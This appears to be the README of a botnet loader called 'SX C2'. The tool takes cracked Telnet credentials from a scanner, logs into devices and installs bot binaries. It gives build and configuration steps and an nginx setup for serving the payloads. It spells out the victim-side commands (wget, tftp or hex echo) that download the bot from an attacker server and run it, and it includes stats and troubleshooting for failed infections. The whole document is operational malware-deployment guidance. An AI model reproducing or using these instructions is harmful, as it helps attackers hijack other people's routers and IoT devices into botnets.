# SX C2 — Loader

Telnet-based bot deployer written in **C**. Reads cracked credentials from stdin, connects to each device via Telnet, logs in, and pushes the bot binary.

The loader is **not a scanner** — it receives credentials from an external scanner tool.

---

## File Reference

```
loader/
└── src/
    ├── main.c              ← entry point — thread pool, stats display
    ├── server.c            ← HTTP file server to serve bot binaries
    ├── connection.c        ← Telnet logic — login and binary push
    ├── binary.c            ← binary transfer over Telnet session
    └── headers/
        ├── includes.h      ← MAIN CONFIG — server IP, thread count, timeouts
        ├── config.h        ← structural config
        ├── telnet_info.h   ← Telnet protocol constants
        └── server.h        ← HTTP server header
```

---

## Configuration Before Build

### 1. HTTP server IP — `loader/src/headers/includes.h`

```c
// IP of the server hosting bot binaries
#define SERVER_ADDR "1.2.3.4"
#define SERVER_PORT 80
```

This must be reachable by victim devices. It serves the bot binaries over HTTP.

### 2. Thread count — `includes.h`

```c
#define MAX_THREADS 500   // simultaneous Telnet connections
// Rule of thumb: ~100KB RAM per thread
// 500 threads ≈ 50MB RAM overhead
```

### 3. Timeouts — `includes.h`

```c
#define CONNECT_TIMEOUT 10   // seconds — Telnet connect timeout
#define READ_TIMEOUT    15   // seconds — response read timeout
```

---

## Build

```bash
cd loader
gcc -O2 -o sx-loader \
    src/main.c \
    src/server.c \
    src/connection.c \
    src/binary.c \
    -lpthread
```

---

## HTTP Server Setup

Bot binaries must be served over HTTP before running the loader.

```bash
# Create directory
mkdir -p /var/www/html/sx

# Copy compiled bot binaries
cp release/sx.* /var/www/html/sx/

# Verify correct filenames (loader uses these)
ls /var/www/html/sx/
# sx.x86  sx.x86_64  sx.mips  sx.mipsel  sx.arm7  sx.arm5  ...

# Start nginx
cat > /etc/nginx/sites-available/sx << 'NGINX'
server {
    listen 80;
    root /var/www/html;
    location /sx/ {
        autoindex off;
    }
}
NGINX
ln -s /etc/nginx/sites-available/sx /etc/nginx/sites-enabled/
nginx -s reload

# Or quick test with Python
cd /var/www/html && python3 -m http.server 80
```

---

## Input Format (stdin)

One credential per line:

```
<ip>:<port> <username>:<password> <arch>
```

**Example:**
```
192.168.1.1:23 admin:admin x86
10.0.0.5:2323 root:root mips
172.16.0.10:23 ubnt:ubnt arm7
```

**Valid architectures:**
```
x86  x86_64  mips  mipsel  arm4  arm5  arm6  arm7  ppc  m68k  sh4  spc
```

---

## Running

```bash
# From a credential file
./sx-loader < credentials.txt

# Piped from a live scanner
./scanner | ./sx-loader

# With ulimit for high thread counts
ulimit -n 65536
./sx-loader < credentials.txt
```

---

## Binary Push Methods

The loader tries three methods in order — best to worst:

### Method 1 — wget (best)
```bash
# Executed on victim device:
wget http://SERVER_ADDR/sx/sx.mips -O /tmp/sx && chmod +x /tmp/sx && /tmp/sx
```

### Method 2 — tftp
```bash
tftp -g -r sx.mips SERVER_ADDR && chmod +x sx.mips && ./sx.mips
```

### Method 3 — echo (slowest — for heavily stripped-down devices)
```bash
# Binary is hex-encoded and pushed character by character
echo -ne '\x7f\x45\x4c\x46...' > /tmp/sx && chmod +x /tmp/sx && /tmp/sx
```

---

## Live Stats Output

```
[*] SX Loader Running
 Bots     : 1247
 Logins   : 3891
 Echoes   : 234
 WGETs    : 892
 TFTPs    : 121
 Fails    : 1544
```

| Field | Description |
|-------|-------------|
| `Bots` | Bots successfully deployed and connected |
| `Logins` | Successful Telnet logins |
| `WGETs` | Binaries pushed via wget |
| `TFTPs` | Binaries pushed via tftp |
| `Echoes` | Binaries pushed via echo |
| `Fails` | Total failed attempts |

---

## ulimit for High Thread Counts

```bash
# Before running loader
ulimit -n 65536
ulimit -s unlimited

# Or permanently in /etc/security/limits.conf
* soft nofile 65536
* hard nofile 65536
```

---

## Troubleshooting

| Issue | Cause | Fix |
|-------|-------|-----|
| All connections refused | Wrong SERVER_ADDR in includes.h | Fix IP, rebuild |
| wget fails on all devices | Server HTTP not reachable from victim | Check server firewall, port 80 |
| `Too many open files` | Thread count too high | `ulimit -n 65536` before run |
| Bot connects but drops | Wrong arch binary pushed | Check arch in credentials |
| Login succeeds, push fails | Device has no wget or tftp | echo method used — will be slow |
| All logins fail | Credential list format wrong | Verify format: `ip:port user:pass arch` |
